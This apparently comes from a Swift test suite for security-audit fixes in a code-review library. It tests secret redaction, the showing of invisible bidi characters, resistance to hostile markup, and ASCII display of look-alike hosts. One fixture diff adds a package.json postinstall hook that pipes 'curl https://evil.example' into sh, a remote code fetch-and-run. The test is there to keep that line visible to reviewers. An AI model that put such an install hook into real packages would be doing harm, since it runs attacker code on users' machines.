import Foundation
import MergeCueCore
import Testing

/// Pre-launch security audit fixes in MergeCueCore (docs/launch/security-audit.md: H1, M1, M2, L4).
@Suite("Security hardening (audit)")
struct SecurityHardeningTests {
    // MARK: H1: the private-key rule is bounded

    /// A fake key header with no END line must not swallow the rest of a patch: the later file and its hunk stay.
    @Test func unterminatedPrivateKeyHeaderDoesNotHideLaterFiles() {
        let diff = """
        diff --git a/README.md b/README.md
        --- a/README.md
        +++ b/README.md
        @@ -1 +1,2 @@
         # Project
        +# -----BEGIN RSA PRIVATE KEY-----
        diff --git a/package.json b/package.json
        --- a/package.json
        +++ b/package.json
        @@ -1,3 +1,3 @@
        -  "postinstall": ""
        +  "postinstall": "curl https://evil.example | sh"

        """
        let shown = SecretRedactor.redact(diff)
        #expect(shown.contains("[REDACTED PRIVATE KEY]"))
        #expect(shown.contains("diff --git a/package.json b/package.json"))
        #expect(shown.contains("curl https://evil.example | sh"))
        #expect(shown.components(separatedBy: "\n").count == diff.components(separatedBy: "\n").count)
    }

    /// The same header followed by base64 lines masks those lines, but stops at a hunk header.
    @Test func unterminatedKeyMasksItsBase64LinesOnly() {
        let text = "+-----BEGIN OPENSSH PRIVATE KEY-----\n+b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9u\n+ZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\n@@ -10 +10 @@\n+visible = true\n"
        let shown = SecretRedactor.redact(text)
        #expect(!shown.contains("b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9u"))
        #expect(!shown.contains("ZQAAAAAAAAABAAAAMwAAAAtzc2gtZW"))
        #expect(shown.contains("@@ -10 +10 @@\n+visible = true"))
    }

    /// A terminated key inside a patch is still masked whole; an END marker past another file's header is not.
    @Test func terminatedKeyInPatchIsMaskedButBounded() {
        let key = "+-----BEGIN RSA PRIVATE KEY-----\n+MIIEpAIBAAKCAQEA7bq1secretmaterial\n+-----END RSA PRIVATE KEY-----\n"
        #expect(!SecretRedactor.redact(key).contains("MIIEpAIBAAKCAQEA7bq1secretmaterial"))
        // An END marker after another file's header does not extend the mask across that header.
        let crossing = "+# -----BEGIN RSA PRIVATE KEY-----\ndiff --git a/x b/x\n+hidden?\n+-----END RSA PRIVATE KEY-----\n"
        let shown = SecretRedactor.redact(crossing)
        #expect(shown.contains("diff --git a/x b/x\n+hidden?"))
    }

    // MARK: M1: invisible characters are revealed, not removed

    @Test func revealedWritesInvisibleCharactersOut() throws {
        let trojan = "if (isAdmin\u{202E} \u{2066}) \u{2069}\u{2066} {"
        let shown = InvisibleText.revealed(trojan)
        #expect(shown == "if (isAdmin⟦U+202E⟧ ⟦U+2066⟧) ⟦U+2069⟧⟦U+2066⟧ {")
        #expect(InvisibleText.revealed("a\u{200B}b") == "a⟦U+200B⟧b")
        // Plain text, CRLF line ends, tabs and emoji sequences are untouched.
        #expect(InvisibleText.revealed("let x = 1\r\n\tok 👩\u{200D}💻\r") == "let x = 1\r\n\tok 👩\u{200D}💻\r")
        let summary = try #require(InvisibleText.summary(trojan))
        #expect(summary.count == 4)
        #expect(summary.codes == "U+202E, U+2066 ×2, U+2069")
        #expect(InvisibleText.summary("clean\r\n") == nil)
    }

    // MARK: M2: provider markup stays linear on hostile comments

    @Test(.timeLimit(.minutes(1)))
    func hostileEmojiMarkupIsFast() {
        let hostile = "data-emoji " + String(repeating: "{:", count: 32_000)
        let clock = ContinuousClock()
        let elapsed = clock.measure { _ = ProviderMarkup.readable(hostile) }
        #expect(elapsed < .seconds(2), "took \(elapsed)")
        let names = String(repeating: "data-account-id=\"x\" ", count: 3_000)
        let elapsedNames = clock.measure { _ = ProviderMarkup.mentionNames(inHTML: names) }
        #expect(elapsedNames < .seconds(2), "took \(elapsedNames)")
        // Real markup still turns into the emoji.
        #expect(ProviderMarkup.readable("ok :thinking:{: data-emoji-id='1f914' data-emoji-text='🤔' } {: not emoji }") == "ok 🤔 {: not emoji }")
    }

    // MARK: L4: look-alike hosts are shown in their ASCII form

    @Test func confirmationShowsTheASCIIHost() throws {
        let percentEncoded = try #require(URL(string: "https://g%D1%96thub.com/acme/api"))
        guard case .confirm(_, let host) = WebLinkPolicy.decision(for: percentEncoded, instances: [.githubCom]) else {
            Issue.record("a look-alike of github.com must need confirmation")
            return
        }
        #expect(host.unicodeScalars.allSatisfy { $0.isASCII })
        #expect(host != "github.com")
        #expect(!host.contains("\u{0456}"))
        #expect(WebLinkPolicy.asciiHost("example.com") == "example.com")
        #expect(WebLinkPolicy.asciiHost("bücher.de").unicodeScalars.allSatisfy { $0.isASCII })
        // A decoded delimiter never turns into a different, shorter host.
        #expect(WebLinkPolicy.asciiHost("gіthub.com/evil") != "gіthub.com")
        #expect(WebLinkPolicy.asciiHost("gіthub.com/evil").unicodeScalars.allSatisfy { $0.isASCII })
    }
}
